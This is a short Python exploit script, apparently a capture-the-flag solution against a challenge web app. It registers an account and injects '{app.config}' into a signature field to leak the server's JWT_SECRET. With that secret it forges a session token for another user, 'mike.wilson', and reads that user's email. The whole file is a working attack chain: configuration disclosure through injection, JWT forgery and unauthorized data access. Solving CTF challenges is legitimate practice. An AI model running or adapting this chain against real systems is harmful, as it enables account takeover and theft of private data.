import requests, jwt, re, html, random
from datetime import datetime, timedelta, timezone


BASE = "http://challenges.1pc.tf:35666"
s = requests.Session()


uname = f"pwn{random.randint(1000,9999)}"
s.post(f"{BASE}/register", data={
   "username": uname,
   "email": f"{uname}@corp.com",
   "password": "x",
   "confirm_password": "x"
})
s.post(f"{BASE}/login", data={"username": uname, "password": "x"})


s.post(f"{BASE}/settings", data={"signature": "{app.config}"})
resp = s.get(f"{BASE}/settings")
secret = re.search(r"'JWT_SECRET':\s*'([^']+)'", html.unescape(resp.text)).group(1)
print(f"[+] Leaked JWT_SECRET: {secret}")


token = jwt.encode({
   'user_id': 4,
   'username': 'mike.wilson',
   'is_admin': 0,
   'exp': datetime.now(timezone.utc) + timedelta(hours=24)
}, secret, algorithm='HS256')


s2 = requests.Session()
s2.cookies.set('token', token)
r = s2.get(f"{BASE}/email/5")


body = html.unescape(re.search(r'<pre>(.*?)</pre>', r.text, re.DOTALL).group(1))
print(body)
